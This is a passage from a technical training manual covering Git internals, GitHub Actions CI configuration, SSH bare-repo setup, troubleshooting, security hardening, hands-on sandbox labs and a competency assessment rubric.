  5. **Quoting Rules**: Values starting with `*`, `{`, `[`, or containing `: ` or `#` must be quoted (`'...'` or `"..."`).
- **Semantic-Level Evaluation**:
  - **Event Triggers (`on:`)**: Controls which webhook payloads (`push`, `pull_request`, `workflow_dispatch`, `schedule`) instantiate a run, filtered by `branches:` / `paths:`.
  - **Least-Privilege `permissions:`**: Top-level `permissions:` sets the `GITHUB_TOKEN` scope for all jobs; setting `permissions:` on a specific `jobs.<id>` **replaces** (does not merge with) the top-level permissions for that job!
  - **Environment (`env:`) & `defaults:` Inheritance**: Top-level `env:` and `defaults.run` cascade down to `jobs.<id>` and `steps[n]`, with narrower scopes overriding identically named keys.
  - **Job DAG (`needs:`)**: Jobs run in parallel by default; `needs: [lint, test]` enforces DAG ordering and passes `needs.<job>.outputs.<key>`.
  - **Supply-Chain Pinning (`uses:`)**: `uses: actions/checkout@<40-hex-SHA> # v4` pins an immutable Git commit OID rather than a mutable tag.
- **Validation & Error Behavior**: `actionlint` (static YAML + expression + shellcheck), `yamllint`, `act` (local runner). Invalid YAML or unparseable expressions **fail-closed** immediately at workflow dispatch before any runner is allocated.

```yaml
name: CI Pipeline
on:
  pull_request:
    branches: [main]
  push:
    branches: [main]

permissions:
  contents: read
  id-token: write   # Required for OIDC federation

jobs:
  validate:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v4
      - name: Lint YAML & Markdown
        run: |
          yamllint -s .
          actionlint
```

---

## 9. Installation and Implementation

### 9.1 Package Installation (Debian/Ubuntu vs. RHEL-Family)
**Debian / Ubuntu**:
```bash
sudo apt update
sudo apt install -y git gnupg openssh-client yamllint
```
**RHEL / Rocky / AlmaLinux**:
```bash
sudo dnf install -y git-core gnupg2 openssh-clients yamllint
```

### 9.2 Manual Bare Git Server Setup over SSH (No Forge Required)
Understanding how a Git server works under the hood removes the "black box" of GitHub/GitLab:
1. Create a dedicated system user with `git-shell` so SSH users cannot open an interactive shell:
   ```bash
   sudo useradd -r -m -d /srv/git -s "$(command -v git-shell)" git
   sudo install -d -m 0700 -o git -g git /srv/git/.ssh
   sudo touch /srv/git/.ssh/authorized_keys
   sudo chmod 0600 /srv/git/.ssh/authorized_keys
   sudo chown git:git /srv/git/.ssh/authorized_keys
   ```
2. Restrict SSH keys in `/srv/git/.ssh/authorized_keys` to disable port forwarding/PTY:
   ```text
   no-port-forwarding,no-X11-forwarding,no-agent-forwarding,no-pty ssh-ed25519 AAAA... alice@workstation
   ```
3. Initialize a bare repository (no working tree, shared group permissions if needed):
   ```bash
   sudo -u git git init --bare --initial-branch=main /srv/git/infra-ops.git
   ```
4. Enforce server-side policy via `.git/hooks/pre-receive` (executable `0755`, owned by `git:git`) to reject force-pushes to `main` or unsigned commits.

### 9.3 Standard Engineering Operations Repository Layout
```text
infra-ops/
├── .github/workflows/ci.yml      # Automated lint, IPAM validation, ADR check
├── docs/
│   ├── adr/
│   │   ├── 0000-adr-template.md
│   │   └── 0001-use-wireguard-site-to-site.md
│   ├── topology/
│   │   └── core-network.mmd      # Mermaid source rendered in CI/MkDocs
│   ├── runbooks/
│   │   └── rb-001-bgp-failover.md
│   └── postmortems/
│       └── 2026-11-15-dns-outage.md
└── ipam/
    └── prefixes.yaml             # Authoritative CIDR allocations
```

---

## 10. Verification and Validation

| Target | Verification Command | Expected Passing Output |
| :--- | :--- | :--- |
| **Git Object Integrity** | `git fsck --full --strict` | Exit `0`, no `missing`, `corrupt`, or `dangling` errors of concern. |
| **Commit Signature (SSH/GPG)** | `git log --show-signature -1` | `Good "git" signature for <email> with ED25519 key SHA256:...` |
| **Effective Config & Precedence** | `git config --list --show-origin` | Shows exact file and value for `user.name`, `gpg.format`, `pull.rebase`. |
| **GitHub Actions Syntax** | `actionlint` | Exit `0`, zero stdout errors. |
| **IPAM Prefix Overlap Check** | `python3 scripts/validate_ipam.py ipam/prefixes.yaml` | Exit `0`, `Checked N prefixes across M VRFs: 0 overlaps`. |
| **Bare Repo SSH Access** | `ssh -T git@git.internal` | `fatal: Interactive git shell is not enabled.` (proves `git-shell` restriction works). |

---

## 11. Troubleshooting

### 11.1 10-Step Structured Engineering Diagnostic Method
1. **Define the Symptom**: Distinguish local working-tree state vs. index vs. local refs vs. remote/CI state.
2. **Preserve Evidence**: Before running destructive commands (`reset --hard`, `gc`), inspect `git status` and `git reflog` or tar `.git/`.
3. **Check Identity & Environment**: Verify `pwd`, `id`, `env | grep GIT_`, and `git rev-parse --show-toplevel`.
4. **Inspect Refs & `HEAD`**: `cat .git/HEAD` and `git show-ref`.
5. **Inspect Index & Working Tree**: `git status --porcelain=v2`, `git ls-files -u` (unmerged conflict stages).
6. **Verify Object Store**: `git fsck --full`.
7. **Trace Transport / Auth**: `GIT_TRACE=1 GIT_TRACE_PACKET=1 GIT_SSH_COMMAND="ssh -vvv" git fetch`.
8. **Inspect CI Runner Context**: Check runner OS, exact commit SHA checked out, OIDC claims, and `env` masking.
9. **Isolate Root Cause**: Reproduce minimally (e.g., `git diff` against merge base `git merge-base HEAD origin/main`).
10. **Remediate & Verify**: Apply minimal fix, confirm with `git fsck` / CI re-run, and document if systemic.

### 11.2 Common Failure Modes & Root-Cause Resolution

#### Failure Mode 1: Detached `HEAD` with "Lost" Commits
- **Symptom**: `HEAD detached at a1b2c3d`; after `git checkout main`, recent commits seem gone.
- **Root Cause**: Commits were created while `HEAD` pointed to a raw OID rather than a branch ref.
- **Resolution**:
  ```bash
  git reflog -n 10                 # Locate the OID of the last commit made in detached state
  git branch recover-work <oid>    # Anchor it to a branch ref
  git checkout recover-work
  ```

#### Failure Mode 2: Rebase / Merge Conflicts
- **Symptom**: `CONFLICT (content): Merge conflict in ipam/prefixes.yaml`.
- **Root Cause**: Both branches modified overlapping lines since the merge base.
- **Diagnostic & Resolution**:
  1. Enable `zdiff3` conflict style (`git config --global merge.conflictStyle zdiff3`) so you see `<<<<<<<` (ours), `|||||||` (common base), `=======`, `>>>>>>>` (theirs).
  2. Inspect unmerged stages: `git ls-files -u` (stage 1 = base, stage 2 = ours, stage 3 = theirs).
  3. Edit file, remove markers, validate syntax (`yamllint`), then `git add <file>` and `git rebase --continue` (or `git commit` for merge).

#### Failure Mode 3: Corrupted Ref or Stale Lockfile
- **Symptom**: `error: cannot lock ref 'refs/heads/main': unable to resolve reference` or `index.lock: File exists`.
- **Root Cause**: Power loss or killed process truncated a ref file (0 bytes) or left a lockfile.
- **Resolution**:
  - Verify no active `git` process (`ps aux | grep git`).
  - If a ref file is 0 bytes, check `.git/logs/refs/heads/main` for the last known valid OID, verify it with `git cat-file -t <oid>`, and restore via `git update-ref refs/heads/main <oid>`.

#### Failure Mode 4: CI/CD Pipeline OIDC / Runner Failure
- **Symptom**: `Error: Not authorized to perform sts:AssumeRoleWithWebIdentity` in CI.
- **Root Cause**: Cloud IAM trust policy `sub` condition expects `repo:org/app:ref:refs/heads/main`, but job ran on a `pull_request` (`refs/pull/42/merge`) or `environment: production` (`environment:production`).
- **Resolution**: Inspect decoded JWT claims in debug output and align the IAM trust policy `sub` / `aud` conditions with least privilege.

---

## 12. Security

- **Cryptographic Commit & Tag Signing**: Unsigned commits allow anyone with push access (or a compromised CI token) to spoof `Author: Linus Torvalds`. Enforce SSH (`gpg.format = ssh`, `user.signingkey = ~/.ssh/id_ed25519.pub`) or GPG signing with `commit.gpgsign = true` and `tag.gpgsign = true`, paired with branch protection requiring verified signatures.
- **Branch Protection & Least Privilege**: Disallow force-pushes and direct pushes to `main`. Require PR reviews from `CODEOWNERS` and passing status checks.
- **Secrets Management**: Never commit credentials, `.env` files, or private keys. Run pre-commit/CI secret scanners (`gitleaks`, `trufflehog`). If a secret is committed, **revoke and rotate it immediately**—rewriting Git history with `git filter-repo` does not un-expose a secret already fetched by clones or caches.
- **CI/CD Supply Chain Hardening (SLSA)**:
  - Pin third-party actions by **full commit SHA** (`actions/checkout@b4ffde65...`), never mutable tags (`@v4`), to prevent upstream tag-hijacking attacks.
  - Set top-level `permissions: read-all` or `permissions: {}` and grant only minimum job-level permissions (`id-token: write`).
  - Isolate self-hosted runners: **never** run untrusted fork PRs on persistent self-hosted runners that hold network access to internal infrastructure.
- **Git `safe.directory` (CVE-2022-24765)**: Prevents malicious `.git/config` files in shared directories from executing arbitrary `core.fsmonitor` or `core.sshCommand` binaries when another user runs `git status`.

---

## 13. Advanced Engineering

### 13.1 Monorepo Scaling: Partial Clones, Sparse Checkout & Commit Graph
For multi-gigabyte repositories:
- **Blobless Clone**: `git clone --filter=blob:none <url>` downloads all commits and trees (full history/blame/log works) and fetches blobs on demand.
- **Sparse Checkout**: `git sparse-checkout init --cone && git sparse-checkout set ipam/ docs/` materializes only required directories in the working tree.
- **Commit Graph & Maintenance**: `git maintenance start` schedules background `commit-graph`, `prefetch`, and `incremental-repack` tasks, keeping `git log --graph` sub-second.

### 13.2 Precision Forensics: `git bisect` and `git worktree`
- **`git bisect`**: Binary search over the commit DAG (`O(log N)`) to pinpoint the exact commit that introduced a regression. Can be fully automated: `git bisect run ./test-regression.sh`.
- **`git worktree add ../hotfix main`**: Checks out a second branch into a separate directory sharing the same `.git/objects/`, avoiding `git stash` thrashing during urgent incidents.

### 13.3 Engineering Operations at Scale
- **Architecture Decision Records (ADRs)**: Stored in `docs/adr/NNNN-title.md`. Statuses: `Proposed` → `Accepted` → `Deprecated` / `Superseded by ADR-XXXX`. Accepted ADRs are **immutable**; new decisions create a new ADR rather than rewriting history.
- **Change Management**: Categorize changes by blast radius (Standard/Low-risk auto-approved via CI; Normal peer-reviewed PR; Emergency expedited with post-incident PR reconciliation).
- **Blameless Postmortems**: Triggered automatically for SEV1/SEV2 incidents or SLO error-budget burns. Structure:
  1. Summary & Impact (duration, affected users/SLOs)
  2. Timeline (UTC timestamps from logs, alerts, Git commits)
  3. Root & Contributing Factors (technical, process, observability)
  4. What Went Well / What Went Poorly
  5. Action Items (concrete engineering tasks with Jira/Git issue IDs, owners, and due dates—never "be more careful").

---

## 14. Practical Laboratories

### Lab 1: Git Internals, Object Recovery, and Rebase Conflict Resolution

1. **Learning Objective**: Construct Git objects manually with plumbing commands, diagnose and recover from a detached `HEAD` and corrupted ref, and resolve a 3-way rebase conflict using `zdiff3`.
2. **Required Knowledge**: Linux shell, basic Git commits/branches.
3. **Required Environment**: Local Linux host or container with `git` ≥ 2.35, `zlib`/Python 3.
4. **Topology**: Local sandbox directory `/tmp/sea-git-lab` (repo `upstream.git` bare + `work/` clone).
5. **Addressing & Naming Plan**: Branches `main`, `feat/ipam-update`; tag `v1.0.0`.
6. **Initial Conditions**:
   ```bash
   rm -rf /tmp/sea-git-lab && mkdir -p /tmp/sea-git-lab
   git init --bare --initial-branch=main /tmp/sea-git-lab/upstream.git
   git clone /tmp/sea-git-lab/upstream.git /tmp/sea-git-lab/work
   cd /tmp/sea-git-lab/work
   git config user.name "SEA Engineer"
   git config user.email "eng@sea.local"
   git config merge.conflictStyle zdiff3
   ```
7. **Tasks**:
   - **Task A (Plumbing)**: Create a file `hello.txt` with `printf "hello\n" > hello.txt`. Hash and write it via `git hash-object -w hello.txt`, inspect it with `git cat-file -t` and `git cat-file -p`, then verify the raw zlib header in Python (`zlib.decompress(...)`). Stage and commit it, then push to `origin main`.
   - **Task B (Conflict & Rebase)**: Create `feat/ipam-update`, modify `hello.txt` to `"hello v2-feat\n"`, commit. Switch to `main`, modify `hello.txt` to `"hello v2-main\n"`, commit. Switch to `feat/ipam-update` and run `git rebase main`. Resolve the conflict keeping both lines, `git add hello.txt`, `git rebase --continue`.
   - **Task C (Fault Injection & Recovery)**: Inject Fault 1 & Fault 2 below and recover without data loss.
8. **Expected Behavior**: Linear history on `feat/ipam-update` atop `main`; recovered branch points to the exact orphaned commit OID.
9. **Verification Commands & Expected Outputs**:
   - `git log --oneline --graph --all` shows linear commit chain.
   - `git fsck --full` exits `0` with no errors.
10. **Failure Scenarios (Deliberate Fault Injection)**:
    - **Fault 1 (Detached HEAD Loss)**: Run `git checkout HEAD~1`, create a new commit `"critical hotfix"`, then run `git checkout main`. The commit is now unreachable from any branch.
    - **Fault 2 (Zeroed Ref)**: Truncate `.git/refs/heads/feat/ipam-update` (`: > .git/refs/heads/feat/ipam-update`). `git status` / `git log` fails on that ref.
11. **Systematic Troubleshooting Guide**:
    - For Fault 1: Run `git reflog`, identify the `"critical hotfix"` OID, create `git branch hotfix <oid>`, verify with `git log hotfix`.
    - For Fault 2: Inspect `.git/logs/refs/heads/feat/ipam-update` to find the last valid OID, verify object existence via `git cat-file -t <oid>`, restore via `git update-ref refs/heads/feat/ipam-update <oid>`.
12. **Cleanup and Recovery**: `rm -rf /tmp/sea-git-lab`.
13. **Further Experiments**: Initialize a SHA-256 repository (`git init --object-format=sha256`) and compare `.git/objects/` directory structure and OID lengths.

### Lab 2: Docs-as-Code Validation Pipeline (IPAM, ADR, and Mermaid Topology)

1. **Learning Objective**: Build a Git-backed Engineering Operations repository with automated IPAM overlap validation, ADR formatting, and CI workflow linting.
2. **Required Knowledge**: YAML, Python basics, CIDR subnetting, Markdown.
3. **Required Environment**: Linux host with `git`, `python3`, `yamllint` (optional: `actionlint`).
4. **Topology**: Single local Git repo `/tmp/sea-ops-lab` with `pre-commit` hook simulating CI checks.
5. **Addressing & Naming Plan**: `VRF: prod` (`10.10.0.0/16` split into `10.10.1.0/24` web, `10.10.2.0/24` db).
6. **Initial Conditions**: Initialize `/tmp/sea-ops-lab`, create `ipam/prefixes.yaml`, `docs/adr/0001-vlan-segmentation.md`, and `docs/topology/net.mmd`.
7. **Tasks**:
   - Write a Python validator `scripts/validate_ipam.py` using stdlib `ipaddress.ip_network()` that groups prefixes by `vrf` and fails (exit `1`) if any two prefixes in the same VRF overlap (`a.overlaps(b)`).
   - Install it as `.git/hooks/pre-commit` (`chmod +x`).
   - Commit valid IPAM, ADR, and Mermaid topology.
8. **Expected Behavior**: Valid commits succeed; overlapping CIDR allocations are blocked before entering history.
9. **Verification Commands & Expected Outputs**: `python3 scripts/validate_ipam.py ipam/prefixes.yaml` exits `0`.
10. **Failure Scenarios (Deliberate Fault Injection)**:
    - Add `10.10.1.128/25` under `VRF: prod` in `ipam/prefixes.yaml` and attempt `git commit`.
11. **Systematic Troubleshooting Guide**: Observe pre-commit rejection (`Overlap detected: 10.10.1.0/24 and 10.10.1.128/25 in VRF prod`), allocate non-overlapping `10.10.3.0/24`, re-stage and commit.
12. **Cleanup and Recovery**: `rm -rf /tmp/sea-ops-lab`.
13. **Further Experiments**: Add a GitHub Actions workflow `.github/workflows/ops-ci.yml` with `permissions: read-all` and validate it with `actionlint`.

---

## 15. Assessment (Competency Levels 1–5)

| Level | Assessment Task & Modality | Passing Standard |
| :--- | :--- | :--- |
| **1 — Fundamental** | **Oral/Written Defense**: Explain the difference between a Git `blob`, `tree`, and `commit`, and why a branch is only a 41-byte pointer. Define IPAM, ADR, and blameless postmortem. | Accurate explanation without notes; correctly traces how changing 1 byte in a file changes the commit OID. |
| **2 — Operational** | **CLI & Man-Page Discovery**: Using only `man git-config` and `man git-log`, configure `zdiff3` conflict style locally and format a log showing commit signatures and graph. | Commands work cleanly; learner locates flags from local `man` pages rather than guessing. |
| **3 — Professional** | **Practical & Config Audit**: Set up SSH commit signing (`gpg.format = ssh`), resolve a 3-way rebase conflict, and audit a `.github/workflows/ci.yml` for overly broad `permissions` or unpinned actions. | Verified signed commit (`git log --show-signature`), clean linear history, all CI security flaws identified. |
| **4 — Advanced** | **Fault-Injection Troubleshooting**: Given a repository with a detached `HEAD` orphaned commit, a corrupted `.git/refs/heads/*` file, and a failing OIDC CI job, recover all data and fix the pipeline. | Zero data loss, `git fsck --full` passes, root cause of OIDC `sub` mismatch explained. |
| **5 — Independent** | **Architecture & Ops Project**: Design a multi-environment GitOps + Docs-as-Code repository (monorepo vs. polyrepo ADR, VRF-aware IPAM schema, Mermaid topology, SEV1 runbook, and blameless postmortem template) and defend trade-offs. | Cohesive, self-consistent architecture with automated CI validation and defensible security/scaling trade-offs. |

---

## 16. References

- **Git Official Documentation & Man-Pages**:
  - `git(1)`, `gitcore-tutorial(7)`, `gitrepository-layout(5)`, `git-config(1)`, `gitformat-pack(5)`, `gitformat-index(5)` — [https://git-scm.com/docs](https://git-scm.com/docs)
  - Chacon, S., & Straub, B. *Pro Git* (2nd ed.), Chapter 10: *Git Internals* — [https://git-scm.com/book/en/v2/Git-Internals-Git-Objects](https://git-scm.com/book/en/v2/Git-Internals-Git-Objects)
- **Standards & RFCs**:
  - RFC 6234: *US Secure Hash Algorithms (SHA and SHA-based HMAC and HKDF)* (SHA-1 and SHA-256 definitions)
  - RFC 4880: *OpenPGP Message Format* (GPG commit/tag signing)
  - RFC 4251 & RFC 8709: *The Secure Shell (SSH) Protocol Architecture* & *Ed25519 and Ed448 Public Key Algorithms for SSH*
  - RFC 4632: *Classless Inter-domain Routing (CIDR)* (IPAM prefix allocation foundation)
- **CI/CD, GitOps & Supply Chain Security**:
  - GitHub Actions Documentation (Workflows, Expressions, OIDC) — [https://docs.github.com/en/actions](https://docs.github.com/en/actions)
  - GitLab CI/CD Documentation — [https://docs.gitlab.com/ee/ci/](https://docs.gitlab.com/ee/ci/)
  - OpenGitOps Principles — [https://opengitops.dev/](https://opengitops.dev/)
  - SLSA (Supply-chain Levels for Software Artifacts) Specification — [https://slsa.dev/](https://slsa.dev/)
- **Engineering Operations**:
  - Architecture Decision Records (ADR / MADR) — [https://adr.github.io/](https://adr.github.io/)
  - Beyer, B., et al. *Site Reliability Engineering* (Google), Chapter 15: *Postmortem Culture: Learning from Failure* — [https://sre.google/sre-book/postmortem-culture/](https://sre.google/sre-book/postmortem-culture/)
